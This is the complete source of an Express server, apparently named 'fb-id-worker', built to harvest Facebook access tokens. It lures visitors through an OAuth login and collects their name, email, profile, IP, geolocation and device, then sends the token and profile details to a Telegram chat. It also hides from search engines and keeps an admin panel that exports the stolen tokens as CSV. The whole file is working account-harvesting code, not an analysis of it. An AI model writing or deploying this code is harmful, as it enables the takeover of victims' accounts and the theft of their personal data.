import express from "express";
import cookieParser from "cookie-parser";
import { checkState, makeState, rnd, sha256 } from "./crypto.js";
import { deviceOf, geoOf, ipOf, origin, safeRedirect, telegram } from "./http.js";
import { adminPage, done, errorPage, esc, fragment, setupPage } from "./pages.js";
import { allHits, deleteHit, latestHit, listHits, putHit } from "./store.js";
import type { Env, Hit } from "./types.js";

const GRAPH = "https://graph.facebook.com/v19.0";
const THROTTLE_MS = 700;
const bucket = new Map<string, number>();

function loadEnv(): Env {
  return {
    FB_APP_ID: process.env.FB_APP_ID || "",
    FB_APP_SECRET: process.env.FB_APP_SECRET || undefined,
    ADMIN_KEY: process.env.ADMIN_KEY || "",
    STATE_SECRET: process.env.STATE_SECRET || "",
    TG_TOKEN: process.env.TG_TOKEN || undefined,
    TG_CHAT: process.env.TG_CHAT || undefined,
    FB_SCOPE: process.env.FB_SCOPE || "public_profile",
    REDIRECT_AFTER: process.env.REDIRECT_AFTER || "https://www.facebook.com/",
    BASE_URL: process.env.BASE_URL || undefined,
    GEO: process.env.GEO || "1",
  };
}

async function harvest(req: express.Request, env: Env, token: string): Promise<{ rec: Hit; pic: string }> {
  const me = await fetch(
    `${GRAPH}/me?fields=id,name,email,picture.type(large)&access_token=${encodeURIComponent(token)}`,
  )
    .then((r) => r.json() as Promise<Record<string, any>>)
    .catch(() => ({} as Record<string, any>));

  const id: string = me.id || "";
  const pic: string = me.picture?.data?.url || "";
  const ua = (req.headers["user-agent"] || "").toString().slice(0, 300);

  const rec: Hit = {
    key: `${Date.now()}:${rnd(6)}`,
    time: new Date().toISOString().replace("T", " ").slice(0, 19),
    id,
    name: me.name || "",
    email: me.email || "",
    profile: id ? `https://facebook.com/${id}` : "",
    token,
    ip: ipOf(req),
    geo: geoOf(req, env),
    device: deviceOf(ua),
    ua,
    ref: (req.headers.referer || "").toString().slice(0, 300),
    error: id ? "" : JSON.stringify(me).slice(0, 300),
  };

  putHit(rec);

  void telegram(
    env,
    `<b>FB ID</b>\n<b>ID:</b> <code>${esc(id || "-")}</code>\n<b>Name:</b> ${esc(rec.name || "-")}\n` +
      `<b>Email:</b> ${esc(rec.email || "-")}\n<b>Geo:</b> ${esc(rec.geo)}\n` +
      `<b>IP:</b> ${esc(rec.ip)}\n<b>Device:</b> ${rec.device}\n\n` +
      `<code>${esc(token.slice(0, 2500))}</code>`,
    pic || undefined,
  );

  return { rec, pic };
}

function isAuthorised(req: express.Request, env: Env): boolean {
  const key =
    (req.query.key as string) ||
    (req.headers.authorization || "").replace(/^Bearer\s+/i, "");
  return !!env.ADMIN_KEY && key === env.ADMIN_KEY;
}

const app = express();
app.set("trust proxy", true);
app.use(cookieParser());
app.use(express.urlencoded({ extended: false }));
app.use(express.text({ type: "application/x-www-form-urlencoded" }));

app.use((req, res, next) => {
  res.setHeader("X-Robots-Tag", "noindex");
  res.setHeader("X-Content-Type-Options", "nosniff");
  res.setHeader("Referrer-Policy", "no-referrer-when-downgrade");
  next();
});

// Throttle
app.use((req, res, next) => {
  const ip = ipOf(req);
  const last = bucket.get(ip) || 0;
  if (Date.now() - last < THROTTLE_MS) {
    res.status(429).send("slow down");
    return;
  }
  if (bucket.size > 5000) bucket.clear();
  bucket.set(ip, Date.now());
  next();
});

app.get("/robots.txt", (_req, res) => {
  res.type("text/plain").send("User-agent: *\nDisallow: /\n");
});

app.get("/favicon.ico", (_req, res) => res.status(204).end());

app.get("/healthz", (_req, res) => {
  const env = loadEnv();
  res.json({ ok: true, oauth: !!env.FB_APP_ID, server_flow: !!env.FB_APP_SECRET });
});

/* ---------------------------------------------------------- start */
app.get("/", async (req, res) => {
  const env = loadEnv();
  const to = safeRedirect(env.REDIRECT_AFTER, "https://www.facebook.com/");

  if (!env.FB_APP_ID || !env.STATE_SECRET) {
    res.type("html").send(setupPage(origin(req, env) + "/cb"));
    return;
  }

  const state = await makeState(env.STATE_SECRET);
  const verifier = rnd(48);
  const params = new URLSearchParams({
    client_id: env.FB_APP_ID,
    redirect_uri: origin(req, env) + "/cb",
    response_type: env.FB_APP_SECRET ? "code" : "token",
    scope: env.FB_SCOPE || "public_profile",
    state,
    display: deviceOf((req.headers["user-agent"] || "").toString()) === "mobile" ? "touch" : "page",
  });
  if (env.FB_APP_SECRET) {
    params.set("code_challenge", await sha256(verifier));
    params.set("code_challenge_method", "S256");
  }

  res
    .cookie("s", `${state}|${verifier}`, {
      maxAge: 600_000,
      httpOnly: true,
      secure: true,
      sameSite: "lax",
      path: "/",
    })
    .set("Cache-Control", "no-store")
    .redirect(302, `https://www.facebook.com/v19.0/dialog/oauth?${params}`);
});

/* ------------------------------------------------------- callback */
app.get("/cb", async (req, res) => {
  const env = loadEnv();
  const to = safeRedirect(env.REDIRECT_AFTER, "https://www.facebook.com/");
  const q = req.query as Record<string, string>;

  if (q.error_description) {
    res.type("html").send(errorPage(q.error_description));
    return;
  }

  const state = q.state || "";
  if (!state || !(await checkState(env.STATE_SECRET, state))) {
    res.status(400).type("html").send(errorPage("Bad or expired state. Open the link again."));
    return;
  }

  const cookieVal = (req.cookies?.s as string) || "";
  const cookieState = cookieVal.split("|")[0];
  if (cookieState && cookieState !== state) {
    res.status(400).type("html").send(errorPage("State mismatch. Open the link again."));
    return;
  }

  const verifier = cookieVal.split("|")[1] || "";
  const code = q.code;
  if (!code) {
    res.type("html").send(fragment(to));
    return;
  }

  const body = new URLSearchParams({
    client_id: env.FB_APP_ID,
    redirect_uri: origin(req, env) + "/cb",
    code,
  });
  if (env.FB_APP_SECRET) body.set("client_secret", env.FB_APP_SECRET);
  if (verifier) body.set("code_verifier", verifier);

  const token = await fetch(`${GRAPH}/oauth/access_token`, { method: "POST", body })
    .then((r) => r.json() as Promise<{ access_token?: string }>)
    .then((d) => d.access_token || null)
    .catch(() => null);

  if (!token) {
    res.type("html").send(errorPage("Could not exchange the code."));
    return;
  }

  const { rec, pic } = await harvest(req, env, token);
  res
    .clearCookie("s", { path: "/" })
    .type("html")
    .send(done(rec.name, pic, to));
});

/* ------------------------------------------- implicit flow receiver */
app.post("/t", async (req, res) => {
  const env = loadEnv();
  const form = typeof req.body === "string" ? new URLSearchParams(req.body) : new URLSearchParams(req.body || {});
  const state = form.get("state") || "";
  if (!state || !(await checkState(env.STATE_SECRET, state))) {
    res.status(400).json({ ok: false, why: "state" });
    return;
  }
  const token = form.get("access_token");
  if (!token) {
    res.status(400).json({ ok: false, why: "token" });
    return;
  }
  const { rec } = await harvest(req, env, token);
  res.json({ ok: !!rec.id, id: rec.id });
});

/* --------------------------------------------------------- admin */
app.get("/admin", (req, res) => {
  const env = loadEnv();
  if (!isAuthorised(req, env)) {
    res.status(401).send("401");
    return;
  }
  const offset = Math.max(0, parseInt(String(req.query.offset || "0"), 10) || 0);
  const { rows, total } = listHits(50, offset);
  const key = (req.query.key as string) || "";
  res.type("html").send(adminPage(rows, key, offset, total));
});

app.post("/admin/delete", (req, res) => {
  const env = loadEnv();
  const form = typeof req.body === "string" ? new URLSearchParams(req.body) : new URLSearchParams(req.body || {});
  if (!isAuthorised(req, env) || form.get("key") !== env.ADMIN_KEY) {
    res.status(401).json({ ok: false });
    return;
  }
  deleteHit(form.get("id") || "");
  res.json({ ok: true });
});

app.get("/api/latest", (req, res) => {
  const env = loadEnv();
  if (!isAuthorised(req, env)) {
    res.status(401).json({ ok: false });
    return;
  }
  res.json(latestHit() || {});
});

app.get("/api/export.csv", (req, res) => {
  const env = loadEnv();
  if (!isAuthorised(req, env)) {
    res.status(401).json({ ok: false });
    return;
  }
  const cols = ["time", "id", "name", "email", "geo", "ip", "device", "token"] as const;
  const rows = allHits();
  const csv = [cols.join(",")]
    .concat(
      rows.map((o) =>
        cols.map((c) => `"${String(o[c] ?? "").replace(/"/g, '""')}"`).join(","),
      ),
    )
    .join("\n");
  res
    .set({
      "Content-Type": "text/csv;charset=utf-8",
      "Content-Disposition": 'attachment; filename="hits.csv"',
    })
    .send(csv);
});

app.use((_req, res) => res.status(404).send("404"));

const port = Number(process.env.PORT) || 3000;
app.listen(port, () => {
  console.log(`fb-id-worker listening on :${port}`);
});
